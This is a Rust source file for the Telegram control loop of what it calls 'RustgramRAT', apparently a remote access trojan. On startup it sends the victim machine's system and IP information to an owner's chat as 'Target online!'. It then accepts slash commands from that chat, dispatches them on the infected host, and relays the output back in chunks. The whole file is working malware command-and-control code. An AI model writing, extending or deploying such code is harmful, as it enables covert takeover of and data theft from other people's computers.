use crate::session::TelegramSession;
use commands::{CommandDispatcher, CommandContext};
use core_crate::models::CommandRequest;
use teloxide::prelude::*;
use teloxide::types::ParseMode;
use std::sync::Arc;

fn parse_args(input: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut current_arg = String::new();
    let mut in_quotes = false;
    let chars = input.chars();

    for c in chars {
        match c {
            '"' => {
                in_quotes = !in_quotes;
            }
            ' ' | '\t' | '\n' | '\r' if !in_quotes => {
                if !current_arg.is_empty() {
                    args.push(current_arg.clone());
                    current_arg.clear();
                }
            }
            _ => {
                current_arg.push(c);
            }
        }
    }
    if !current_arg.is_empty() {
        args.push(current_arg);
    }
    args
}

pub async fn run_bot(token: String, owner_id: Option<u64>, dispatcher: CommandDispatcher, ctx: Arc<CommandContext>) -> anyhow::Result<()> {
    let session = TelegramSession::new(token);
    let bot = session.get_bot();
    
    let dispatcher = Arc::new(dispatcher);

    tracing::info!("Starting RustgramRAT bot...");

    if let Some(owner) = owner_id {
        let system_info = ctx.system_service.get_system_info().await.unwrap_or_else(|_| "Unknown System Info".to_string());
        let ip_info = ctx.network_service.get_network_info().await.unwrap_or_else(|_| "Unknown IP".to_string());
        let startup_message = format!("Target online!\n\nSystem Info:\n{}\n\nNetwork Info:\n{}", system_info, ip_info);
        
        let _ = bot.send_message(teloxide::types::ChatId(owner as i64), startup_message).await;
    } else {
        tracing::warn!("Bot started without an Owner ID. It is currently open to commands from ANY user.");
    }

    teloxide::repl(bot, move |bot: Bot, msg: Message| {
        let dispatcher = dispatcher.clone();
        let ctx = ctx.clone();
        let owner_id = owner_id;

        async move {
            if let Some(owner) = owner_id {
                if msg.chat.id.0 as u64 != owner {
                    tracing::warn!("Unauthorized access attempt from user: {}", msg.chat.id);
                    return Ok(());
                }
            }

            let text = msg.text().or_else(|| msg.caption());
            if let Some(text) = text {
                if text.starts_with('/') {
                    let parsed_parts = parse_args(text);
                    if parsed_parts.is_empty() {
                        return Ok(());
                    }
                    let cmd_name = parsed_parts[0].trim_start_matches('/').to_string();
                    let args = parsed_parts.into_iter().skip(1).collect();
                    let file_id = msg.document().map(|d| d.file.id.clone())
                        .or_else(|| msg.photo().and_then(|p| p.last().map(|ph| ph.file.id.clone())));
                    
                    let first_space = text.find(|c: char| c.is_whitespace());
                    let raw_args = if let Some(idx) = first_space {
                        text[idx..].trim().to_string()
                    } else {
                        String::new()
                    };

                    let req = CommandRequest {
                        command_name: cmd_name,
                        args,
                        raw_args,
                        user_id: msg.chat.id.0 as u64,
                        file_id,
                    };

                    match dispatcher.dispatch(&req, &ctx).await {
                        Ok(response) => {
                            let msg_text = response.message;
                            let limit = 4000;

                            if msg_text.len() <= limit {
                                let mut send = bot.send_message(msg.chat.id, msg_text);
                                if let Some(pm) = response.parse_mode {
                                    if pm == "Html" {
                                        send = send.parse_mode(ParseMode::Html);
                                    }
                                }
                                if let Err(e) = send.await {
                                    tracing::error!("Failed to send message: {}", e);
                                }
                            } else {
                                let mut current_chunk = String::new();
                                for line in msg_text.lines() {
                                    if current_chunk.len() + line.len() + 1 > limit {
                                        if current_chunk.is_empty() {
                                            let mut word_chunk = String::new();
                                            for word in line.split_whitespace() {
                                                if word_chunk.len() + word.len() + 1 > limit {
                                                    if word_chunk.is_empty() {
                                                        let chars: Vec<char> = word.chars().collect();
                                                        for chunk in chars.chunks(limit) {
                                                            let chunk_str: String = chunk.iter().collect();
                                                            if let Err(e) = bot.send_message(msg.chat.id, chunk_str).await {
                                                                tracing::error!("Failed to send chunk: {}", e);
                                                                return Ok(());
                                                            }
                                                        }
                                                    } else {
                                                        if let Err(e) = bot.send_message(msg.chat.id, word_chunk.clone()).await {
                                                            tracing::error!("Failed to send chunk: {}", e);
                                                            return Ok(());
                                                        }
                                                        word_chunk.clear();
                                                        word_chunk.push_str(word);
                                                        word_chunk.push(' ');
                                                    }
                                                } else {
                                                    word_chunk.push_str(word);
                                                    word_chunk.push(' ');
                                                }
                                            }
                                            if !word_chunk.is_empty() {
                                                if let Err(e) = bot.send_message(msg.chat.id, word_chunk).await {
                                                    tracing::error!("Failed to send chunk: {}", e);
                                                    return Ok(());
                                                }
                                            }
                                        } else {
                                            if let Err(e) = bot.send_message(msg.chat.id, current_chunk.clone()).await {
                                                tracing::error!("Failed to send chunk: {}", e);
                                                return Ok(());
                                            }
                                            current_chunk.clear();
                                            current_chunk.push_str(line);
                                            current_chunk.push('\n');
                                        }
                                    } else {
                                        current_chunk.push_str(line);
                                        current_chunk.push('\n');
                                    }
                                }
                                if !current_chunk.is_empty() {
                                    if let Err(e) = bot.send_message(msg.chat.id, current_chunk).await {
                                        tracing::error!("Failed to send chunk: {}", e);
                                        return Ok(());
                                    }
                                }
                            }
                        }
                        Err(e) => {
                            if let Err(e) = bot.send_message(msg.chat.id, format!("Error: {}", e)).await {
                                tracing::error!("Failed to send error message: {}", e);
                            }
                        }
                    }
                }
            }
            Ok(())
        }
    })
    .await;

    Ok(())
}
